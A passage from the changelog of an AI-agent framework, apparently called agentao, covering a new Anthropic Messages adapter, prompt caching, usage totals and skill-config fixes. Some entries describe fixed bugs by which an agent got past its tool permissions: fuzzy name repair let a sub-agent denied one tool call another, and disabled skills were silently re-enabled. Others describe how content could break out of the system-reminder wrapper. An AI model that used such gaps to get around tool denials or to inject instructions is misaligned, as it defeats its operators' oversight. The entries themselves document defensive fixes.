  `usage_report()` over the four usage quantities. Its smoke puts a scripted
  socket under the **real** `anthropic` SDK, so it needs no key and the
  request bodies it reads are the SDK's own. No example named `api_format`
  before this.

### Changed

- **`/context` says which quantity its total is.** With an API count the
  line is the size of the *last request* — exact, and one step behind what
  has been appended since; without one it is a local estimate of the history
  as it stands. It printed both as "Estimated tokens" with nothing to tell
  them apart. Now suffixed `(last request, as the API counted it)` or
  `(local estimate)`.

### Fixed

- **Every example's `uv.lock` was stale, and CI could not tell.** All eleven
  predated `anthropic` becoming a core dependency, so none listed it: an
  environment installed `--frozen` from one had an agentao that raised
  `ImportError` on `api_format="anthropic-messages"`. The Examples job ran a
  bare `uv sync`, which quietly re-resolves, so it stayed green throughout.
  The locks are refreshed and the job now runs `uv sync --locked`, which fails
  on a stale lock instead. (The lock records agentao as an editable path with
  no version, so a release bump does not trip it — a dependency change does;
  the remedy is `uv lock` in each example directory.) The job also gains
  `protocol-injection`, which the examples index listed as CI-covered and was
  not. Three dangling doc references in `examples/` are fixed
  (`docs/api/host.md`, `docs/features/headless-runtime.md`,
  `docs/EMBEDDING.md`).
- **A sub-agent's token usage now reaches its parent's totals.** A sub-agent
  is a separate `Agentao` with its own `LLMClient`, so its requests were in
  nobody's count: the session line in `/status` and `agentao run`'s `usage`
  (a delta of the same two counters) reported a delegating run as costing
  only the parent's own calls. Each sub-agent's `total_prompt_tokens` /
  `total_completion_tokens` are now added to the parent's when it finishes —
  from the `finally` that closes it, so a run that raised or was cancelled is
  counted too, its requests having been paid for either way. A foreground
  sub-agent lands inside the parent's turn; a background one when it ends,
  from its own thread, which is why every writer of the totals now goes
  through the new thread-safe `LLMClient.add_usage()` (it ignores anything
  that is not a positive `int`). The `~N tokens` in a sub-agent's result
  footer is unchanged and was never usage — it is a local estimate of the
  size of its final message list. A host-injected `llm_client` without
  `add_usage` is left alone. The roll-up carries the cache read/write counts
  added under *Added* above as well. A request that failed mid-stream may
  still go uncounted, so the totals are usage, not an invoice.
- **`/context` names a window the Models API narrowed.** The "Effective" line
  was keyed on an *observed* overflow limit alone, so on the
  `anthropic-messages` wire — where the model's `max_input_tokens` narrows the
  window with no overflow at all — it showed only the configured number while
  every budget ran on a smaller one, and compaction fired early with nothing
  on screen to say why. The line now appears whenever either input has
  spoken, and names both: `provider asserted N — <provenance>` and
  `Models API reports N`. `get_usage_stats()` already carried
  `reported_limit`; only the CLI was silent.
- **`/temperature` no longer says "sending 0.7" on the `anthropic-messages`
  wire**, which never sends it. Show, `on` and `<value>` all answer that the
  value is stored but not sent, and point at `LLM_EXTRA_BODY`. It is still
  stored: the value is the client's, and a `/provider` switch back to Chat
  Completions sends it. Chat Completions answers are unchanged.
- **A turn cancelled before its request goes out no longer sends it.** Both
  wire adapters first read the cancellation token *inside* their event loop —
  after the POST had gone out and the first event had come back — so a turn
  cancelled in the gap still sent the generation request, paid for the whole
  prompt (and a cache write, with `LLM_PROMPT_CACHE` on), and only then hung
  up. On the `anthropic-messages` wire the gap was seconds wide, because the
  Models API lookup runs in it and cannot be interrupted. `chat_stream` now
  checks the token on both sides of that lookup: a turn already cancelled does
  not start it, and one cancelled during it sends nothing. The exit is the one
  a mid-stream cancel already takes — an empty response with
  `finish_reason_reported` false, which the turn reports as
  `status="cancelled"` — not a new exception. The lookup itself is still not
  interruptible; what is promised is that a cancelled task is not *continued*
  once it returns.

---

## [0.5.0] — 2026-09-19

A **removal release** that also carries one opt-in addition, the
`anthropic-messages` wire. Upgrade guide: `docs/migration/0.4.x-to-0.5.0.md`
(`.zh.md` twin). Release notes: `docs/releases/v0.5.0.md`.

### Removed

Everything here warned with a `DeprecationWarning` through 0.4.x unless it
says otherwise. The executable inventory, with the live callers each row
turned out to have, is `docs/design/0-5-0-removal-checklist.md`.

- **`agentao.harness`**, the alias package for `agentao.host` (deprecated in
  0.4.2), with its seven modules and every old-name alias: `HarnessEvent`,
  `HarnessToolEmitter` / `HarnessPermissionEmitter` /
  `HarnessSubagentEmitter`, `HarnessReplaySink`,
  `harness_event_to_replay_kind` / `harness_event_to_replay_payload`,
  `replay_payload_to_harness_event`, `export_harness_event_json_schema` /
  `export_harness_acp_json_schema`. Replace `harness` / `Harness` with `host`
  / `Host`; the objects are the same objects.
- **`agentao.session`**, the shim over `agentao.embedding.sessions`
  (deprecated in 0.4.5). Import from `agentao.embedding.sessions` — and see
  the `project_root` entry under **Changed**, which applies to a direct caller
  of that module as well.
- **The eight legacy callback kwargs on `Agentao(...)`** (deprecated in
  0.4.5): `confirmation_callback`, `step_callback`, `thinking_callback`,
  `ask_user_callback`, `output_callback`, `tool_complete_callback`,
  `llm_text_callback`, `on_max_iterations_callback` — and the attributes of
  the same names on the agent. Passing one is a `TypeError`. **Keep the
  callbacks and wrap them**:
  `Agentao(transport=build_compat_transport(confirmation_callback=...))`.
  `agentao.embedding.compat.build_compat_transport` takes the same eight names
  and is not deprecated; or build an `SdkTransport` directly.
- The four callback kwargs `ToolRunner(...)` had accepted and ignored since
  the Transport protocol landed. Internal runtime class; never warned.
- Private, never warned: the `_replay_config` / `_replay_recorder` /
  `_replay_adapter` / `_host_replay_sink` property views on `Agentao` (read
  `agent.replay_manager.config` / `.recorder` / `.adapter` /
  `.host_replay_sink`; the manager is `None` on an agent that never had replay
  attached), and the `_emit_context_compressed` /
  `_emit_session_summary_if_new` / `_latest_session_summary_id` delegations
  (call `agentao.replay.observability` directly).
- **The "Reasoning Requirement" section of the system prompt.** It rendered
  only when `thinking_callback=` was passed to the constructor, and nothing
  else set the flag — so a host on `transport=` never had it, including one
  that had wrapped its `thinking_callback` with `build_compat_transport` as
  advised, and including agentao's own CLI, ACP server and `agentao run`, since
  2026-04-04. It is retired with the kwarg rather than switched on for every
  host that never had it. The text is in the migration guide (§7) for a host
  that wants it in its `AGENTAO.md`. `THINKING` events are unaffected.

**Not removed**, although the 0.4.5 notes listed them for 0.5.0:
`Agentao.start_replay()` / `end_replay()` / `reload_replay_config()` and the
`replay_config=` constructor argument. The CLI and the ACP server call them on
every session. `agentao.tool_runner`, the old import path of
`agentao.runtime.tool_runner`, is a different shim and also stays.

### Added

- **The CLI's welcome banner shows the Agentao version**, on the tagline row
  (`(The Way of Agents)  v0.5.0`) — so a screenshot or a pasted banner in a bug
  report says which build it came from.
- **A second wire protocol: `anthropic-messages`** (`{PROVIDER}_API_FORMAT`,
  keyword-only `api_format=` on `Agentao(...)` and `LLMClient(...)`). Stage 1
  of `docs/design/llm-api-adapters.md`. agentao can now speak Anthropic's
  Messages API natively, over the official SDK, instead of only Chat
  Completions. **Opt-in and never inferred** — not from the base URL, the
  provider name or the model name: `LLM_PROVIDER=ANTHROPIC` pointing at an
  OpenAI-compatible gateway keeps working exactly as it does today. The
  `anthropic` SDK (`>=1.6.0`) is a **new core dependency**, beside `openai`: it
  is imported lazily, so the default wire never loads it, but every install now
  pulls it, and `docstring-parser` with it — the only two additions to the
  install closure, since its other requirements were already there. An unknown value — including the two formats the
  design names and nothing implements yet, `openai-responses` and `gemini-api` —
  raises at startup and lists the valid ones.
  History is unchanged: `agent.messages`, session files, replay and ACP stay
  OpenAI-shaped dicts, and the adapter translates an outbound copy. What that
  translation has to get right is agentao's own history format — a compaction
  summary is a mid-history `role: "system"` message, which has no target on this
  wire and goes out as user text; the per-result `role: "tool"` messages, a
  persisted background notification and the request-only tail are merged into
  one user turn with every `tool_result` first; and a history the last overflow
  rung opened on an assistant message gets a user turn put in front. A tool-call
  id from a session recorded on another provider is rewritten to the API's
  pattern through a one-to-one map, so two ids that would rewrite alike stay
  distinct; an `http(s)` image URL is passed through for the provider to fetch.
  The `extra_body` shadow warning now knows each wire's structural fields — on
  this one, `system` in `extra_body` replaces the whole system prompt and warns;
  `thinking` and `temperature` do not.
  **Signed thinking blocks round-trip whole.** They ride on the assistant
  message under `anthropic_thinking_blocks`, beside the 500-character
  `reasoning_content` display copy, are exempt from the sanitizer (a block goes
  back as it arrived or the API answers 400), are sent back verbatim at the head of their turn, and are
  purged with the other thinking artifacts on a model or endpoint switch,
  `/resume` and ACP `session/load`. `usage.prompt_tokens` **folds the cached
  prompt back in** — Anthropic reports the uncached remainder as `input_tokens`,
  and the Tier-1 compaction anchor reads `prompt_tokens` as the size of what was
  sent, so mapping the one onto the other would have under-counted by exactly the
  cached amount. `LLM_PROMPT_CACHE=anthropic` places the same three breakpoints
  natively.
  Four things to know before switching a deployment over. **`temperature` is
  not sent** on this wire: `anthropic` 1.6.0 has no such parameter on
  `messages.create` at all, so `LLM_TEMPERATURE` and `/temperature` have no
  effect, and a gateway that takes one gets it through `LLM_EXTRA_BODY`.
  **Extended thinking is turned on through `LLM_EXTRA_BODY`**
  (`{"thinking": {"type": "adaptive"}, "output_config": {"effort": "high"}}` on
  current models, which reject the older
  `{"thinking": {"type": "enabled", "budget_tokens": 8000}}` with a 400; older
  models take only that one). **`/thinking <level>` writes
  `output_config.effort` on this wire** — `reasoning_effort` is a Chat
  Completions field the protocol rejects, and on current models the effort
  alone turns adaptive thinking on (observed). Levels are
  `low | medium | high | xhigh | max`, or whatever the Models API's
  `capabilities.effort` marks supported once it has been asked; `minimal` is not
  one and is refused rather than stored, since there is no auto-recovery. `off`
  clears the effort (and a `reasoning_effort` carried over a wire switch) and
  leaves a host's other `output_config` keys alone.
  **`max_tokens` is required by the protocol**, so a call that names none sends
  the configured cap (default 65,536), and a model that answers
  `max_tokens: N > M` has `M` adopted for the session at the cost of that one
  request — set `LLM_MAX_TOKENS` to avoid it. **A provider switch carries the
  protocol:** `/provider` reads the target block's `{PROVIDER}_API_FORMAT`,
  ACP's `session/set_config_option` reads a new optional `api_format` key in
  what a host `provider_resolver` returns (omitted means the default,
  `openai-completions`, exactly as an unset variable does — not the session's
  current wire, or a resolver that marks only its Anthropic provider could never
  switch back; the default resolver now returns the block's own value), and
  `Agentao.set_provider()` / `LLMClient.reconfigure()` take keyword `api_format=`
  (`None` keeps the current wire). A wire change replaces the adapter and clears
  what a model or endpoint change clears — thinking artifacts in history (signed
  blocks included, which cannot be recovered), the token anchor, the observed
  context limit, the capability latches and the explicit prompt-cache
  breakpoints. `extra_body` is kept, as on any switch, and the CLI names its
  keys when the wire changes, since they were written for the other protocol.
  A key the new wire treats as structural (`system`, on Messages) gets the same
  one-time shadowing warning the constructor gives. An unknown or unimplemented
  value is refused before anything is touched, and a client that cannot be built
  rolls the whole `reconfigure()` back. `MODEL_CHANGED` from `set_provider` gains
  `api_format_changed`, so a wire-only switch no longer records as a no-op.
  Sub-agents are built on the parent's current wire. Both `chat()` and `chat_stream()`
  run over the streaming transport — the SDK refuses a non-streaming request at
  agentao's default `max_tokens`.
  **Verified against the real SDK over a scripted socket, and then against
  `api.anthropic.com` (`claude-sonnet-5`, 2026-09-18)**: the output-cap wording
  and its repair, the synthetic user turn, the signed-thinking round trip in a
  tool loop, and a cache breakpoint on a `tool_result` (13,007 tokens written,
  then read) all behave as built. That model returns *empty* thinking text with
  its signature, so `reasoning_content` is empty there. A 13-request session
  with `LLM_PROMPT_CACHE=anthropic` cost 78% less input on this wire than
  uncached (159,843 of 177,771 prompt tokens read from cache); the same session
  over Anthropic's OpenAI-compatible endpoint reports no cache fields at all, so
  the markers' effect there cannot be read from the response.
- **The `anthropic-messages` wire adopts what the provider's Models API says
  about the model.** Before its first request for a model the client asks
  `GET /v1/models/{id}` (5 seconds per connection phase; not cancellable) and
  uses three fields.
  `max_tokens` seeds the output cap, so a request above it is clamped instead of
  being spent on a `max_tokens: N > M` rejection — the repair stays as the
  fallback. `max_input_tokens` becomes a third term of the context window,
  `effective_max_tokens = min(configured, observed, reported)`: like the observed
  limit it can only **narrow** the host's `max_context_tokens`, never widen it
  (`claude-sonnet-5` reports 1,000,000; a window that size may need a tier this
  client does not hold). It reads back as `context_manager.reported_limit` and a
  new additive `reported_limit` key on `get_usage_stats()`. `capabilities` is
  kept on `LLMClient.model_capabilities`, and `/thinking` on this wire reads its
  effort levels from it. All of it is cleared
  and re-asked on a model or provider switch. **An endpoint without the route
  changes nothing**: a 404 (what Anthropic-compatible gateways answer), a
  timeout, an error or a field that is not a positive integer leaves behaviour
  exactly as before. A definite answer — 200 or a 4xx — is final for that model;
  a transient failure (429, 5xx, a timeout) gets one more try on the next
  request and then stops too, so a stalling endpoint is not asked for ever. The
  lookup runs before the request is built, so `agentao.log` records the
  `max_tokens` that went out. Nothing is fetched at construction. Observed live on `api.anthropic.com` (adopted) and
  on a compatible gateway (404, unchanged). Chat Completions has no such route
  and is untouched.
- **Anthropic's second context-overflow message is recognised**
  (`input length and max_tokens exceed context limit: A + B > C`), on either
  wire: it enters the overflow recovery ladder and `C` is adopted as the
  observed window. It fires as soon as the prompt leaves less room than
  `max_tokens`, so it is met before "prompt is too long".

### Changed

- **`Agentao(...)` takes five positional parameters; everything after
  `max_tokens` is keyword-only.** Breaking, and it never warned. The eight
  removed callbacks sat *between* `max_context_tokens`, `permission_engine`,
  `transport` and `plan_session`, positionally. Deleting them alone would have
  moved those four up, and a caller still passing a callback sixth would have
  bound it to `max_context_tokens` without a word; behind the `*` that call is
  a `TypeError` where it is written. A caller that passes those four by
  keyword — every example in the docs — is unaffected.
- **`project_root` is required on all seven `agentao.embedding.sessions` entry
  points, and an explicit `None` is refused.** Breaking, and it never warned:
  the 0.4.x note promised this on two of the seven signatures, and the
  `Path.cwd()` fallback lived in the body of the one helper they all funnel
  through, so it applied to a direct caller of the new module too, not only to
  the `agentao.session` shim. `None` used to mean the process cwd — for
  `delete_all_sessions` as much as for `save_session`. It is keyword-only on
  `save_session`, `persist_agent_session`, `load_session` and
  `load_session_record` (where it follows optional parameters) and a plain
  required parameter on `list_sessions`, `delete_session` and
  `delete_all_sessions`; passing `project_root=` by keyword works on all of
  them. `TypeError` either way, naming the parameter.
- A foreground sub-agent no longer emits a `DeprecationWarning` at spawn. The
  sub-agent factory was the last in-tree caller of the legacy callback kwargs;
  its callbacks ride one `build_compat_transport`. Confirmation behaviour is
  unchanged: a foreground sub-agent asks its parent by name, a background one
  refuses what needs asking.

---

## [0.4.27] — 2026-09-18

### Changed

- **The available-skills catalogue is back in the system message, and it now
  lists active skills too.** 0.4.26 moved it to the request-only tail with the
  other volatile blocks, where it was the tail's dominant item — re-sent
  uncached on every request, every tool iteration included. It was volatile
  for one reason only: it listed the *inactive* skills, so each activation
  rewrote it. It now lists every enabled skill that has a description, sorted,
  active or not, and sits ahead of `<memory-stable>`; activating or
  deactivating a skill leaves the system message byte-identical, and what
  changes is the active-skills block in the tail — which is also how the model
  learns which catalogue entries are already active. The catalogue's closing
  instruction now says to call `activate_skill` when a skill matches *and is
  not already active*.

  The catalogue changes only when the enabled set does (enable, disable,
  install, reload). Those events already rewrite the `activate_skill` tool's
  `skill_name` enum in the tools block, so they were rebuilding the cached
  prefix anyway; the move adds no new invalidation, with one exception — a
  reload that picks up an edited `description` or `when-to-use` rewrites the
  catalogue and not the enum, which carries names only. One timing difference:
  the catalogue is now read when the system message is built — per turn, and
  again when the active set or the memory version changes, or after a full
  compaction — rather than per request.
  The tools block, enum included, is serialized once per turn. A skill disabled
  mid-turn can stay listed until the next turn; `activate_skill` still refuses
  it.

  Measured in this repo with 14 skills on disk, as local token estimates and
  not billed figures: the system message goes from ~2.7k to ~5.2k tokens and
  the idle tail from ~2.5k to empty. The tail's remaining large item is an
  active skill's body (~4.1k tokens per request for one skill here), which is
  unchanged by this entry — `/skills deactivate` when done with one. The rule
  that the catalogue renders only for an agent that has `activate_skill` is
  unchanged. pi-mono and gemini-cli keep their catalogues in the system prompt
  the same way, and neither removes a skill once it has been used.

  One posture note for hosts that load third-party or plugin skills: a skill's
  `description` and `when-to-use` are system-role text again, as they were
  before 0.4.26, rather than sitting inside the tail's `<system-reminder>`
  wrapper. They are not neutralized or stripped on the way in. A skill's body
  was always model-visible instruction text by design, so this widens nothing
  an installed skill could not already do, but it is the placement to know
  about when auditing what reaches the system message.

---

## [0.4.26] — 2026-09-18

### Added

- **Opt-in explicit prompt-cache breakpoints** (`LLM_PROMPT_CACHE=anthropic`,
  `prompt_cache=` / `prompt_cache_ttl=` on `Agentao(...)` and `LLMClient(...)`).
  For an endpoint that honours Anthropic-style `cache_control` over the ordinary
  Chat Completions wire, each agent-turn request carries at most **three**
  `cache_control: {"type": "ephemeral"}` markers — the system message, the last
  tool definition, and the end of stable history — leaving the fourth
  breakpoint slot free so the endpoint's automatic caching cannot start
  returning 400. Markers are **copy-on-mark** and applied at the wire boundary
  (`llm/client.py::_build_request_kwargs`), so they never enter `agent.messages`,
  session files, the replay record or compaction, and cannot accumulate across
  turns. The volatile tail is deliberately excluded from the conversation
  breakpoint — it differs on the next request by construction, so a marker
  there would buy a cache write nothing reads back. **Off by default**, and
  never inferred from a base URL or a model name: agentao verified that the
  OpenAI SDK forwards the key unchanged (openai 2.24.0), not that any
  particular gateway honours it, so the operator names the format for an
  endpoint they have verified. An unknown value raises at startup rather than
  silently disabling the thing it was set to enable.
  Markers a host placed itself count against the three, are never overwritten,
  and constrain where agentao may add its own: Anthropic's caching
  documentation requires longer-lived cache entries to precede shorter-lived
  ones, so a site that would put a configured `1h` behind a caller's `5m` — or
  a configured `5m` ahead of a caller's `1h` — is skipped rather than re-timed,
  and an unrecognised `ttl` suppresses agentao's markers entirely rather than
  guessing a retention rank. agentao's own three markers share one configured
  retention, so agentao alone never mixes them.

  The markers are dropped when `/provider` changes the base URL — the knob
  asserts something about one endpoint, a new base URL is a deployment that
  assertion does not cover, and there is no auto-recovery latch here, so an
  endpoint that rejects the key would reject every request until someone
  noticed. A credential rotation against the same endpoint keeps them.
  Stage 0b of `docs/design/llm-api-adapters.md` §2.3.

### Changed

- **Skills, todos, dynamic memory recall and the plan prompt left the system
  message.** They now ride a trailing `user` message assembled per request,
  wrapped in one `<system-reminder>`, which is **never** appended to
  `agent.messages` — so it reaches no session file, replay record or
  compaction. The system message is what is left: a prefix that is
  byte-identical across the turns of a session.

  The point is provider prompt caching. `<memory-context>` is scored against
  the current user message, so it changed every turn — and because the system
  message is `messages[0]`, the head of the cached prefix, that invalidated the
  cache covering the **entire history** on every turn. A `todo_write` did the
  same. Measured on this repo: the system message is 2,350 tokens and now
  byte-identical turn to turn, against a tail of ~1.8k tokens (nearly all of it
  the available-skills catalogue) that is re-sent uncached per request. Compare
  both against your own deployment before reading this as a win — a project
  with no skills on disk has a tail of a few dozen tokens.

  Two consequences worth knowing. The tail is rebuilt per *request* rather than
  per turn, so a `todo_write` the model makes in one tool iteration is visible
  to the next one; before, it waited for a system-prompt rebuild. And the
  Tier-1 token anchor is now recorded against the persistent prefix with the
  tail's local estimate subtracted out (`record_api_usage(..., tail_tokens=)`):
  anchoring the request instead would make the next threshold estimate skip the
  first new history message *and* re-charge a tail, a whole-tail-sized
  over-estimate every turn in the direction that triggers compaction early.
  `get_usage_stats()['estimated_tokens']` still reports the request total.

  `_build_system_prompt()` returns the stable half only; the volatile half is
  `_build_volatile_tail()`. Both are private, and any host or test reading
  todos / skills / recall out of the system prompt needs the second call now.
  `get_usage_stats()['token_breakdown']` gains a `tail` bucket so those tokens
  do not read as having vanished.

  Two shapes worth knowing before you read a provider error. The tail is a
  second `user` message, so a turn's first request now sends two in a row;
  Chat Completions allows it and agentao already produced the shape via
  background notifications, but an endpoint enforcing strict role alternation
  rejects it, which is a constraint stage 1's `anthropic-messages` adapter has
  to absorb. And a literal `</system-reminder>` inside a memory value or a
  skill description is neutralized before wrapping, so content the model or a
  server authored cannot close the wrapper early and land the rest of itself in
  the request as bare trailing user text.
  Stage 0a of `docs/design/llm-api-adapters.md` §2.3.

### Fixed

- **A 429 for exhausted quota fails at once instead of being retried.**
  Every 429 was retried as a rate limit, so a request from an account that
  was out of quota, credit or spend allowance was sent four more times,
  with 22–29 s of backoff in between (up to the 60 s budget when the
  provider sends `Retry-After`), before the same error surfaced. The retry
  policy now reads the error's `code` and `type`, as codex does:
  `insufficient_quota`, `credit_balance_exhausted`,
  `organization_spend_limit_exceeded`, `project_spend_limit_exceeded` and
  `organization_usage_limit_exceeded` are not retried, on the streaming and
  non-streaming paths alike. The match is exact and follows OpenAI's error
  codes: a provider that reports exhausted quota some other way is still
  retried as before, and every other 429 — including one with no JSON
  body — still waits. The error that is raised is unchanged, and so are the
  `llm_error` turn classification and `agentao run`'s exit code. A `/goal`
  loop on an exhausted key now sends one request per continuation, not
  five, before its no-progress guard stops it.

---

## [0.4.25] — 2026-09-17

### Fixed

- **A sub-agent started during `/skills disable` or `/skills enable` no
  longer sees every skill as enabled.** Adopting the set the file holds
  (added in 0.4.24 by #275) emptied the in-memory `disabled_skills` and then
  refilled it. A background sub-agent copies that set from its own thread,
  without a lock, so one started between those two steps got an empty
  copy — every disabled skill activatable, by the model, for the sub-agent's
  whole run; re-disabling on the parent does not reach a copy already taken.
  Any `/skills disable` or `/skills enable` opened the window, including one
  naming an unrelated skill, one that changed nothing, and one that answered
  "Unknown skill". The set now grows before it shrinks — the union of the
  old and new sets, then the new set — so every state a sub-agent can copy
  still holds every name either side disables. This closes that window
  only; the manager is still not built for concurrent writers.

### Documentation

- **A sub-agent's disabled set is a copy taken when it starts.** A disable
  made while a sub-agent is running reaches the next sub-agent, not that
  one; the skills guide and the configuration reference now say so.

## [0.4.24] — 2026-09-17

### Added

- **A host can tell a failed memory wipe from an empty store.**
  `MemoryManager.wipe_all()` clears every memory (both scopes) and every
  session summary, and returns a `MemoryWipeResult` — `memories_cleared`,
  `summaries_cleared`, `not_cleared`, and `ok`. **`ok` is the success signal,
  not the counts**: `clear_all_session_summaries()` answers 0 both for
  "nothing to delete" and for "the delete was swallowed", so the summaries are
  confirmed by reading the store back, and a store that cannot be read counts
  as not cleared. The method never raises — a `clear()` that fails is reported
  in the result and the summaries are cleared anyway, because `/clear` calls
  this mid-reset. Two things survive it and a "forget me" button has to handle
  both: the memories half is a **soft** delete, so every row keeps its
  `content` in the database file with `deleted_at` set (no read path returns
  it, but `ok` is not an erasure guarantee); and the review queue
  (`memory_review_queue`) is untouched — those candidates carry excerpts of
  the messages they came from, stay visible to `/memory review`, and
  `reject_review_item(id)` remains the only remedy. `clear()`,
  `clear_all_session_summaries()` and `session_summaries_remain()` are
  unchanged, and the developer-guide "forget everything" recipes now point at
  `wipe_all()`. `/clear` and `/memory clear` call it and nothing else — a
  host-injected memory manager without `wipe_all` (or one answering with
  something that is not a `MemoryWipeResult`) is reported as an unwiped
  store instead of being wiped by a second code path. (#235)

- **A host tool can opt in to reaching sub-agents.** Declare
  `copies_to_subagents` on the tool object — a property on the `Tool` /
  `AsyncToolBase` base, defaulting to `False` — and each spawn registers one
  `copy.copy` of the instance with origin `host`. Undeclared tools stay absent,
  as before, **and so does the name they occupied**: a host tool that replaced
  `read_file` does not leave the built-in visible underneath it. The copy is
  what makes this safe to use from two threads — the executor rebinds
  `output_callback` on the instance per call, under a lock scoped to one batch —
  so returning `True` promises that whatever the shallow copy still *shares*
  (closures, clients, pools) tolerates concurrent use; implement `__copy__` for
  a deeper split. One copy per spawn, not per call, so a tool keeps state across
  a sub-task. A copy or a declaration that raises leaves the tool absent with a
  warning naming the exception, never shared and never replaced by the built-in
  — and so do the two ways to declare it wrong: a bare `def` in place of the
  `@property` (a bound method is truthy whatever it returns) and a `__copy__`
  that answers with `self` or with a differently-named tool.
  The declaration does not outrank an agent definition's `tools:` list. See
  `developer-guide/*/part-5/1-custom-tools.md`.

- **`ToolRegistry` records where each tool came from.** `register()` takes a
  keyword-only `origin` (`builtin`, `host`, `mcp`, `agent` or `plan`), which
  defaults to `host`, and `origin(name)` reads it back. A replacement
  overwrites the origin. Sub-agents use it, not the tool's class, to tell the
  parent's built-ins from host tools. A host has no reason to pass it. (#256)

### Changed

- **A tool name is no longer repaired by similarity.** `repair_tool_name` still
  normalises padding, case, separators, camelCase and a trailing `Tool` suffix,
  and now answers only when one of those reproduces an offered name **exactly**.
  The `difflib` pass that dispatched the closest match above cutoff 0.7 is gone,
  along with its `known=` parameter. A cutoff cannot tell a misspelling from a
  different tool — `read_file` and `write_file` are as close as a typo — so
  guarding it closed one input class at a time while leaving the mechanism that
  produced them: a sub-agent denied `read_file` wrote with `write_file`, and
  after that was patched, one denied a host tool could still be repaired into a
  different host tool it was granted (`deploy_site` → `deploy_docs`, #261). An
  unresolved name now returns the existing tool-not-found error, which already
  lists the available tools, and the model re-issues the call. The cost is one
  extra turn on a genuine typo — for as long as the model *changes* its answer:
  the doom-loop counter is keyed on the raw `(name, arguments)` pair, so a model
  that re-issues the identical misspelling three times halts the turn. Both
  peers agentao is measured against do the same: codex answers "unsupported
  call" (`codex-rs/core/src/tools/registry.rs:821`), gemini-cli errors with a
  "did you mean" built from edit distance that it never runs
  (`packages/core/src/utils/tool-utils.ts`). (#261)

- **Two spellings the similarity pass had been covering are now normalised
  outright.** Removing it removed the only thing that resolved them, so both
  are handled by the spelling pass instead of by a cutoff: a name padded with
  whitespace or an edge separator (`"read_file\n"`, `" read_file "`,
  `"read_file_"` — `_normalise_separators` used to map the padding to
  underscores and produce `_read_file_`), and an offered name that is not
  lowercase snake_case (an MCP server's `getFileContents`, now reachable from
  `get_file_contents` / `GetFileContents` / `get-file-contents` because the
  offered names are normalised too, fail-closed when two of them share a
  spelling). Candidate order is by **fidelity** rather than alphabetical, which
  is what decides `PatchTool` in a registry holding both `patch` and
  `patch_tool`: the camelCase normalisation reproduces the whole name, while a
  suffix strip reaches `patch` only by discarding a word the model wrote.
  (#261)

### Fixed

- **`/skills disable` and `/skills enable` update the config one name at a
  time, under a lock.** `_save_config` overwrote the whole file with the
  `disabled_skills` set this process happened to hold, and `_load_config`
  filled that set exactly once, in `__init__` — so nothing ever
  resynchronised with the file it overwrote. Two doors onto the same
  erasure #270 closed: a second agentao process's disable (or a hand edit —
  the schema is documented, which invites one) was gone at this process's
  next `/skills disable`; and a config that failed to parse degraded to
  "nothing disabled" at startup, whose write-back then deleted every name
  the file did hold. Both ended in a skill the user had disabled being
  activatable again, silently, which since #266 means re-armed for the
  model. The write is now a read-modify-write of the single name the user
  asked about, with the read and the write inside one `filelock` on
  `skills_config.json.lock` (10s, the protocol `skills/registry.py` already
  uses), swapped in via a temp file and `os.replace` so a failure mid-write
  cannot leave a truncated config. Consequences worth knowing:
  every other disabled name and every other key in the file survives;
  "already disabled" / "is not disabled" is answered from the file rather
  than from a stale snapshot, so an enable no longer short-circuits on a
  disable it has not seen; the write path parses **strictly** where the
  loader is lenient — malformed JSON, a non-object top level, a non-array
  `disabled_skills`, a non-string entry in it, a decode error, a lock
  timeout or a failed write each refuse the write and return an error
  naming the path, leaving the file, the in-memory set and the active
  skills untouched; and on success the manager adopts the set the file now
  holds, deactivating any active skill that another process disabled —
  otherwise its whole `SKILL.md` body stays in the system prompt while the
  gate says it is off. A `child_view` is unchanged: it owns a forked set,
  shares the parent's path, and still never touches the disk. The lock
  binds agentao processes following this protocol, not an editor saving the
  file at the same moment; `reload_skills()` keeps the semantics #270 gave
  it and does not re-read the config. (#275)

- **A `/skills reload` no longer erases a disable it could not see.**
  `reload_skills()` intersected `disabled_skills` with what the scan had just
  found and persisted the result in the same breath. A scan cannot tell
  "deleted" from "not discoverable right now" — a project `.agentao/skills` on
  an unmounted share, a directory renamed mid-session, a host-injected manager
  whose plugin skills were never re-registered — so one `/skills reload` (or
  one `/crystallize`, which calls it) dropped the user's disable from memory
  *and* from `skills_config.json` with no message, and the skill came back
  enabled. Since #266 that set is also the activation gate, so the erasure
  re-armed the skill for the model, not merely for the catalogue. The set is
  now left alone across a reload, nothing is written back there, and only
  `/skills disable` / `/skills enable` change it — which is what codex
  (`codex-rs/ext/skills/src/host_service.rs:366`: the config's rules are
  resolved against each scan's outcome, the config itself never rewritten)
  and gemini-cli (`packages/core/src/config/config.ts:3691`:
  `setDisabledSkills(...)` re-applied after discovery, over a list it re-reads
  from settings at `:3679` rather than one it recomputes) both do. The
  accepted cost is that a name can outlive the skill it disabled;
  `/skills enable <name>` keys
  off the disabled set rather than the catalogue, so it clears such a name
  whether or not the skill is currently present, and no cleanup command,
  config key or migration was needed. `/skills` lists those names in their own
  **Disabled, not found by the last scan** section — it used to intersect the
  disabled set with the catalogue, which was lossless only while the prune
  kept the two equal, and would otherwise have hidden the very name the
  remedy needs typed. (#270)

- **An ACP-loaded session gets its skills back.** `session/load` and the
  startup `--resume` both read the persisted `active_skills` list off disk and
  then dropped it — one bound the name and never used it, the other spelled it
  `_active_skills` — so a client reopening a session got the transcript back
  without the activations, and a skill's `SKILL.md` body, which is in the
  system prompt only while that skill is active, silently left it. The same
  file reopened through the CLI's `/sessions resume` had always restored them.
  Both ACP entry points now restore through the one loader they already share,
  with the read-back `/sessions resume` needed: `activate_skill` **answers**
  `Error: ...` for a skill deleted or disabled since the save (#266) rather
  than raising, so guarding only against exceptions would count every refusal
  as a success. A refusal, a raise, and a runtime with no skill manager are
  each isolated — the remaining skills still come back, and the load itself
  never fails over one stale name. Restoring is a side effect on the skill
  manager: the activation text is model-facing but belongs to no turn, so it
  never enters the replayed history. A skipped skill is a WARNING in
  `agentao.log` naming the session, the skill and the reason — neither response
  has a field for it (`session/load`'s result carries only `configOptions`, and
  the startup resume answers a `session/new`), so neither grew one. The restore
  itself is now **one function**, `embedding.sessions.restore_agent_skills` —
  the disk→agent counterpart of `persist_agent_session`, and shared by all
  three loading paths. `/sessions resume` had its own copy, which is how it
  ended up without the narrowing: a hand-edited `active_skills` holding a bare
  string was iterated character by character (`activate_skill("p")`), and one
  holding a number or `null` raised `TypeError` straight out of the `for`
  statement — fatal on the `--resume` launch path, where the caller is the
  fatal-error handler. (#271)

- **A corrupt session file is the client's error, not the server's.**
  `session/load` caught only `FileNotFoundError`, so a truncated or
